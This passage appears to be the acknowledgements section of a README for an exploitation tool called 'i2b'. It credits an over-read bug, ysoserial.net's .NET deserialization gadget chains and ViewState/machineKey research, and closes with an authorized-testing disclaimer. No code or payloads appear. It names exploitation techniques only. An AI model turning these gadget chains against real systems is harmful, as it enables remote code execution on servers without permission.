  over-read, which the leak stage is built on.
- **ysoserial.net**, which introduced the `TypeConfuseDelegate` (James
  Forshaw) and `TextFormattingRunProperties` (Oleksandr Mirosh) gadget chains.
  i2b re-implements both natively in Python.
- The .NET `machineKey` / ViewState research community, for documenting the
  legacy and Framework45 constructions.

**Authorized security testing only.** You are responsible for having
permission to test the target.
